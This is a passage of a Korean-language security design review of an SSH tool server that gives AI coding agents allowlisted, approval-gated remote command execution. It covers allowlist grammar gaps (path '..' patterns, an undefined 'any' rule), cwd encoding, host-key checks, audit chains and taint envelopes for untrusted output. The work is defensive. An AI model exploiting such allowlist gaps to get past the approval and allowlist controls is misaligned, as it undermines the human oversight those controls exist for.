본문에 모든 nonce가 나타날 확률은 난수 공간에 의존. 무한 루프 가드(재시도 N회 후 fail) 경미 권고.

### L-R2-5. taintId 단조 증가 예측 가능성

`t1,t2,…`는 사람 가독용으로 타당. 보안 토큰이 아님 — 스펙이 그렇게 씀. 경미.

### L-R2-6. Windows 0600 경고만

§6-3·§9-8 — 라운드1 환경(Windows 11)과 정합. 경미·알려진 한계.

### L-R2-7. 설정 단일 소스

`SENTINEL_SSH_CONFIG` → `~/.sentinel-ssh/config.json` 한 줄 — 레퍼런스 5단 폴백 대비 **명백히 옳다.** 공격 없음. 유지.

---

## 7. 구현 가능성 / 모호성 / 범위

### 두 엔지니어가 다르게 만들 모호성 (구체)

| # | 모호성 | 갈리는 결과 |
|---|---|---|
| 1 | **cwd/env → wire 인코딩** | `cd -- 'cwd' && cmd …` vs `cd cwd` 비인용 vs env를 `export` 접두 vs ssh2 env 채널 요청 |
| 2 | **`any` 소비 규칙·args 길이** | §4 C-R2-2 — 동일 config 다른 허용 집합 |
| 3 | **`pattern` 엔진** | JS `/u` · ReDoS 가능 대량 패턴 · 사용자 앵커 중복 `^` |
| 4 | **localPath 허용 루트 / remotePath prefix** | T8만 있고 §6 스키마 필드 없음 → cwd 상대? 홈? 설정? |
| 5 | **Grant HMAC 키** | 파일? 메모리 랜덤(재시작 무효)? 테넌트별? |
| 6 | **`shellFamily: posix-sh` 신뢰** | 설정만 vs 원격 프로브 |
| 7 | **호스트키 교체 절차** | 툴만 추가 vs 파일 수동 편집 |
| 8 | **`structuredContent` 스키마 필드 집합** | exitSignal null 표현, auditIncomplete 위치 |
| 9 | **커넥션 풀 idle TTL 수치** | "있음"만 있고 초 단위 기본값 없음 |
| 10 | **policyEpoch 해시 입력** | 파일 바이트 전체 vs canonical JSON |

이 중 **1·2·4**는 보안 의미에 직접 영향 → 슬라이스 1 구현 전 스펙 한 페이지 보강 권고.

### 슬라이스 크기

한 슬라이스에 묶인 것:

- 6툴 + 단일 파이프라인 + 인용기 + allowlist 엔진 + WeakMap vet + elicitation Grant + JSONL 해시 체인 + 자체 TOFU 저장소 + taint 봉투·세션 + 풀 + Docker 다축 매트릭스 + 메타테스트  

**구현 가능하나 두껍다.** 연구 §7-1 MVP는 5툴·더 얇은 정책이었다. 현재 스펙은 "중간 티어 진입"에 가깝다.

### 자르라면 (우선순위)

1. **유지 필수:** `ssh_exec` + 인용기 + allowlist + host key hard-fail + audit.begin 실패 시 거부 + truncate→taint 순서.  
2. **유지 강권:** `ssh_exec_shell` 항상 승인, `ssh_list_hosts`, `ssh_approve_host_key`.  
3. **잘라 다음 슬라이스 후보:** `ssh_upload`/`ssh_download`(경로 정책 스키마 완성 후), 감사 해시 체인(우선 append-only 0600), taint 승인 표시는 유지하되 세션 집합 고도화 미룸.  
4. **자르지 말 것:** 와이어=string 모델, WeakMap vet, PolicyMeta 폐쇄 유니온, 자체 신뢰 저장소(또는 동등한 단순 TOFU).

한 팀이 2주 단위로 나눈다면: (A) exec+quote+policy+hostkey+docker T1/T2 (B) shell+approve+grant+audit (C) SFTP+taint display+풀 고도화.

### 구현 가능성 총평

**구현 가능하다.** 라운드1 대비 스펙은 "미작성 구간을 채워 공격 가능한 문서"가 되었다.  
차단선은 철학이 아니라 **allowlist 매칭 알고리즘·cwd 조립·경로 정책 스키마** 세 곳의 문장 부족이다. 여기만 고정하면 두 엔지니어 산출물이 수렴한다.

---

## 8. 이번 라운드에서 내가 확신하지 못하는 것

1. **ssh2 `hostVerifier`에 전달되는 키 객체**가 모든 키 타입(ed25519/rsa/ecdsa)에서 "타입+blob 바이트 동치" 비교로 충분한지, 인증서 호스트 키 환경에서의 동작 — 슬라이스 1이 인증서를 제외해도 협상 우선순위로 타입 불일치 false reject가 얼마나 잦을지 실측 없음(스펙 T5가 일부 커버 예정).  
2. **MCP elicitation + Grant HMAC**을 Claude Code 실버전에서 5분 TTL·단일이 충분히 맞는지; Codex 경로에서 Approver 부재 시 제품이 "allowlist-only 도구"로 쓰일 수 있는지 사용자 의도와의 정합.  
3. **`[{any:true}]` 예시의 저자 의도**가 rest인지 one인지 — 텍스트만으로는 rest에 가깝게 읽히나 배열 원소 하나에 필드 `any`는 one으로도 읽힘. C-R2-2는 이 불확실성에 의존.  
4. **T4 eslint 커스텀 룰**을 이 레포가 실제로 유지할지 — 스펙 강제가 코드 리뷰 마찰로 퇴화할 가능성(레퍼런스 규율 붕괴와 동형).  
5. **출력 봉투가 실모델에서 순응률** — 차별화 축의 제품 가치. 기술 결함이 아니라 유효성 미지수(§1-1과 동일).  
6. **이 라운드 리뷰의 한계:** 스펙만 읽었고 구현·테스트 코드는 없음. "LANDED"는 문서 착지이며 코드 착지가 아님.  
7. **긍정적 확신:** F1 모델 정직화, F2 WeakMap, F5 폐쇄 유니온, truncate→taint, 자체 trust store 선택, denylist 폐기, 설정 단일 소스, exit≠0 의미론은 **지금 형태로 유지할 가치가 있다.** 신규 치명 이슈는 주로 **§6 allowlist 문법의 정밀도**에 몰려 있다.

---

### 라운드 2 요약

| 영역 | 결과 |
|---|---|
| 라운드1 반영 | 대부분 **LANDED + 수정 옳음**. 약점: F8c cwd 와이어, F3 잔존 원격 해석(문서화됨). |
| 거부 2건 | **둘 다 방어 가능.** pty 필드 거부는 라운드1 권고 철회. |
| 인용기 논쟁 | **저자 승.** 라운드1 예시는 부정확. 보증 이동 모델은 타당. "total"은 NUL 제외·ForceCommand 제외로 살짝 과언. |
| 신규 치명 | 경로 `pattern`+`..`, `any`/길이 미정의, 래퍼 argv0+anyRest. |
| 슬라이스 | 구현 가능·두꺼움. 알고리즘·cwd·경로 스키마만 고정하면 착수 가능. |

끝.
